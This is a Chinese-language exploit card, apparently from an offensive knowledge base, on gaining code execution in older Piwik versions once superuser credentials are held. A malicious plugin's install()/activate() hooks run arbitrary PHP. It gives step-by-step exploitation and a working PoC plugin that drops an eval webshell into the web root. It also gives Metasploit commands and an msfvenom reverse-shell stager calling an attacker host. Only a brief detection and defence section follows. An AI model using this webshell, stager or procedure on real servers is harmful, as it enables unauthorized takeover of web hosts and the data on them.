---
id: web-php-rce-piwik-superuser-plugin-upload-install-hook-webshell
title: Piwik 超级管理员上传恶意插件 ZIP 激活即 RCE：插件管理器回调插件类的 install()/activate() 生命周期钩子执行任意 PHP；plugins 目录不解析 PHP，改由钩子往站点根目录写 webshell
type: scenario
domain: web
path: web/php/rce
technique: piwik-superuser-plugin-upload-install-hook-webshell
tags:
- php
- piwik
- rce
- plugin-upload
- webshell
- authenticated
- superuser
- lifecycle-hook
- plugin-activation
- file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: 2.14.0、2.16.0、2.17.1、3.0.1（原文引用公开报告所列影响版本，其他未测试；原文另称 3.0.3 之前默认允许自定义插件上传）
verification:
  verified_by: verifier-V1515
  verified_at: '2026-12-22T08:02:23+08:00'
  notes: 已对照原文核对：超级管理员上传插件 ZIP 激活时 Manager::activatePlugin→loadPlugin→install()/activate() 生命周期回调执行任意 PHP，plugins 目录不解析 PHP 故由钩子往根目录写 shell 或反弹；affected_versions 与原文明确表述一致；dedup 仅命中自身、与 limesurvey 插件卡 sink 不同；外链截图未下载，卡内结论均由正文代码/文字支撑。
url: /docs/web/php/rce/web-php-rce-piwik-superuser-plugin-upload-install-hook-webshell/
draft: false
kb_aliases:
- Piwik 插件 RCE
- Piwik 超级管理员 RCE
- Piwik superuser RCE
- Piwik 插件上传 getshell
- Piwik 自定义插件上传
- Piwik 插件激活代码执行
- Piwik plugin upload RCE
- Piwik plugin install hook
- 插件生命周期钩子写马
- 插件 install 方法 webshell
---

## 一句话结论

拿到 Piwik 超级管理员（superuser）账号后，可在后台插件管理里上传自制的插件 ZIP（`<name>/<name>.php` + `<name>/plugin.json`）；插件被激活时插件管理器 `Manager::activatePlugin()` 会加载插件类并调用 `install()`（首次安装时）与 `activate()`，攻击者在这些生命周期方法里写任意 PHP，即可在 Piwik 根目录落地一句话 webshell 或发起反向连接，把超级管理员权限稳定升级为 Web 进程的代码执行。注意：plugins 目录下的 PHP 不会被直接执行，因此不能简单把一句话 PHP 丢进插件包里，必须借生命周期钩子把 shell 写出去或直接反弹。

## 原理

- Piwik 是 PHP + MySQL 的开源 Web 统计应用。原文称 3.0.3 之前默认允许自定义插件上传；插件包结构要求为 `<插件名>/<插件名>.php`（命名空间 `Piwik\Plugins\<插件名>`，类名与插件名一致并继承 `\Piwik\Plugin`）加 `<插件名>/plugin.json`（`name`、`description`、`version`、`theme` 等元数据）。
- 激活请求的处理链：后台插件列表的「激活」链接形如 `index.php?module=CorePluginsAdmin&action=activate&...&nonce=<nonce>&pluginName=<name>`（带 CSRF nonce）。`CorePluginsAdmin\Controller::activate()` 先 `initPluginModification(ACTIVATE_NONCE)` 校验 nonce，再调用 `$this->pluginManager->activatePlugin($pluginName)`。
- `Piwik\Plugin\Manager::activatePlugin()` 的逻辑：`loadPlugin($pluginName)` 经 `makePluginClass()` 把插件文件实例化成插件类对象；随后 `installPluginIfNecessary($plugin)` 判断该插件是否已安装，未安装时执行插件类实现的 `install()` 方法（`executePluginInstall`）；最后调用 `$plugin->activate()`。
- 关键点：插件代码是被框架按生命周期**主动回调**的（`install()`、`uninstall()`、`activate()`、`deactivate()`），而不是让浏览器直接访问插件目录里的 PHP 文件。所以即使 plugins 目录无法直接执行 PHP（原文实测：把带 shell 的压缩包直接上传可以成功，但 plugins 目录下的 PHP 不会被解析执行），在 `install()` 里照样能执行任意 PHP：`fopen("shell.php","w")` 写一句话、或者 `stream_socket_client`/`fsockopen` 发反弹连接。
- 生命周期钩子的调用时机与次数：`install()` 安装插件时执行一次；`uninstall()` 卸载插件时执行一次；`activate()` 激活插件时可多次执行；`deactivate()` 停用插件时可多次执行。需要重复触发时把 payload 放进 `activate()`（每次激活/停用都会跑）。
- 相对路径写入的落点：`fopen("shell.php","w")` 的相对路径以 PHP 进程当前工作目录为基准（Piwik 入口在站点根，实测激活后 shell.php 生成在 Piwik 根目录），因此一句话可直接被 Web 访问；若部署的 cwd 不确定，可先用 `phpinfo()` 之类探测或改用绝对路径。
- 该利用本质上不是「越权绕过」，而是「管理员可控的服务端代码执行能力」：插件机制没有代码签名或沙箱隔离，超级管理员安装并激活插件本就等价于以 Web 进程身份执行任意 PHP，因此这属于「超级管理员凭据 → RCE」的转化型漏洞。
- 公开的 Metasploit 模块 `exploit/unix/webapp/piwik_superuser_plugin_upload` 把该流程自动化（登录超级管理员 → 上传恶意插件 → 激活 → 建立 meterpreter 会话）。原文实测该模块有时会失败、或首次成功之后难以再次复现，于是给出手动变通：在模块的 `generate_plugin` 里打印 `payload.encoded`（或改用 `msfvenom -p php/meterpreter/reverse_tcp ... -f raw` 生成同样的 PHP stager）→ 把 stager 填进插件的 `install()` → 手动上传插件并点击激活 → 监听端收到反向连接。

## 触发条件

- 目标运行 Piwik 3.0.3 之前的版本（原文引用公开报告列出的影响版本为 2.14.0、2.16.0、2.17.1、3.0.1，实测 3.0.1；其他版本原文未测试），且仍开启自定义插件上传功能。
- 攻击者已掌握超级管理员凭据（或已能进入超级管理员后台会话），因为上传与激活都要求登录态与对应的 CSRF nonce。
- 能构造符合 Piwik 插件规范的 ZIP：`<name>/<name>.php` 中类名/命名空间正确并继承 `\Piwik\Plugin`，同目录有 `plugin.json`。
- Web 进程对 Piwik 根目录（或其他想写 shell 的目录）有写权限；若走反弹 shell，则目标能主动外连到攻击者监听的 IP:端口。

## 利用步骤

1. 用超级管理员用户名/口令登录 Piwik 后台。
2. 构造恶意插件目录：`pwned/pwned.php`（`namespace Piwik\Plugins\pwned; class pwned extends \Piwik\Plugin` 中实现 `install()`，写入一句话或放置 stager）和 `pwned/plugin.json`（`name/description/version/theme`），压成 `pwned.zip`。
3. 进入后台 Administration（`index.php?module=CoreAdminHome&action=home...`）→ 插件 →「安装新插件/上传插件」，上传 `pwned.zip`，提示上传成功。
4. 在插件列表中点击「激活」：请求 `module=CorePluginsAdmin&action=activate&pluginName=pwned&nonce=<nonce>` 触发 `activatePlugin()` → `loadPlugin()` → `install()` 执行 payload。
5. payload 执行结果验证：原文中 `install()` 里 `fopen("shell.php","w")` 写入 `<?eval($_POST['pass']);?>`，激活后 Piwik 根目录出现 `shell.php`，访问 `http://<target>/piwik-3.0.1/shell.php` 以 POST `pass=phpinfo();` 即可执行。
6. 想要交互式会话：用公开 Metasploit 模块（`set USERNAME / PASSWORD / RHOST / TARGETURI / exploit`），或把 `msfvenom -p php/meterpreter/reverse_tcp LHOST=<ip> LPORT=<port> -f raw` 生成的 PHP stager 粘进 `install()` 并手动上传激活，监听端收到反向连接后即可交互。
7. 需要重复触发时：把 payload 移到 `activate()`（每次激活/停用都执行）；`uninstall()` 可作为卸载时的一次性触发点。

## PoC

```php
// pwned/pwned.php：上传插件并激活后，在 Piwik 根目录写出 shell.php
<?php
namespace Piwik\Plugins\pwned;
class pwned extends \Piwik\Plugin {
  public function install()
  {
    $myfile = fopen("shell.php", "w") or die("Unable to open file!");
    $content = "<?eval(\$_POST['pass']);?>";
    fwrite($myfile, $content);
  }
}
```

```json
// pwned/plugin.json
{
  "name": "pwned",
  "description": "DESCRIPTION",
  "version": "1.0",
  "theme": false
}
```

```text
# 打包与触发
zip -r pwned.zip pwned/
后台 → 安装新插件 → 上传 pwned.zip → 上传成功后点击「激活」
激活请求形如：
index.php?module=CorePluginsAdmin&action=activate&idSite=1&period=day&date=yesterday&nonce=<nonce>&pluginName=pwned
# 验证
POST /piwik-3.0.1/shell.php  pass=phpinfo();
```

```text
# 公开 Metasploit 模块（自动化：登录 → 上传插件 → 激活 → meterpreter）
msf > use exploit/unix/webapp/piwik_superuser_plugin_upload
msf exploit(piwik_superuser_plugin_upload) > set USERNAME admin
msf exploit(piwik_superuser_plugin_upload) > set PASSWORD <superuser-password>
msf exploit(piwik_superuser_plugin_upload) > set RHOST <target>
msf exploit(piwik_superuser_plugin_upload) > set TARGETURI /piwik-3.0.1/
msf exploit(piwik_superuser_plugin_upload) > exploit
```

```text
# 手动反弹变体：模块不稳定时的替代路径
msfvenom -p php/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=4444 -f raw > c.php
# 把 c.php 内容（stream_socket_client/fsockopen → eval($b) 的 stager）放进插件的 install()，
# 再手动上传插件 zip 并在后台点击激活；或在模块 generate_plugin 里 print_status("data:#{payload.encoded}") 打印出来
```

```php
// 多钩子变体（各方法分别在安装/卸载/激活/停用时被调用）
public function install()   { /* 安装插件时执行一次 */ }
public function uninstall() { /* 卸载插件时执行一次 */ }
public function deactivate(){ /* 关闭插件时可多次执行 */ }
public function activate()  { /* 激活插件时可多次执行 */ }
```

## 变体与关联

- 关联 [[web-php-rce-limesurvey-admin-plugin-install-webshell]]：同为「后台插件上传 ZIP → webshell」的管理员到 RCE。区别：LimeSurvey 把插件解压到 `upload/plugins/` 后由 Web 直接访问其中的 PHP；Piwik 的插件目录不解析 PHP，必须依赖框架在激活时回调插件类的 `install()`/`activate()` 生命周期钩子来执行代码。
- 关联 [[web-generic-file-upload-wordpress-admin-malicious-plugin-file-put-contents-webshell]]：WordPress 也是后台上传恶意插件，但靠插件被加载时执行 `file_put_contents` 写马；Piwik 是插件管理器在安装/激活时显式调用生命周期方法，且写入动作由攻击者在钩子里自己写。
- 关联 [[web-php-rce-hybbs-admin-template-plugin-zip-upload-unzip-webshell]]：另一类「后台插件/模板 ZIP 上传」思路，机制为解压落地 webshell。
- 变体：其他生命周期钩子 `uninstall()`/`deactivate()`/`activate()` 也可作为执行点（安装/卸载一次，启停多次）。
- 变体：公开 Metasploit 模块自动完成登录 + 上传 + 激活 + meterpreter；不稳定时手动上传由 `msfvenom` 生成的 `php/meterpreter/reverse_tcp` stager 到 `install()`。
- 边界：plugins 目录不直接执行 PHP（原文实测把含 shell 的压缩包直接上传后 plugins 下不能执行）——必须通过钩子写出去或反弹；插件结构不符合规范（命名空间/类名/plugin.json）加载会失败；只对 3.0.3 之前默认允许自定义插件上传的部署成立，且需要超级管理员凭据。

## 检测与防御

- 升级到 Piwik 3.0.3 及以上（不再默认允许自定义插件上传），或关闭/收紧插件上传功能、改为离线审批。
- 超级管理员强口令 + 双因素认证，限制后台访问来源；监控超级管理员账号异常登录与口令爆破。
- 检测：`CorePluginsAdmin` 的插件上传/激活请求（`action=uploadPlugin`、`action=activate`）后紧接新文件出现；plugins 目录新增插件目录；Piwik 根目录或其它 Web 目录新增 `.php` 文件；插件 PHP 中出现 `fopen(...,"w")`/`file_put_contents`/`eval`/`stream_socket_client` 等；Web 进程异常外连（反弹 shell）。
- 防御：web 根目录与 plugins 目录做文件完整性监控；对 PHP 写文件与出站连接做主机/网络层限制；启用 WAF 规则拦截对 `CorePluginsAdmin` 的可疑插件操作；对 `shell.php` 等异常落地文件告警。
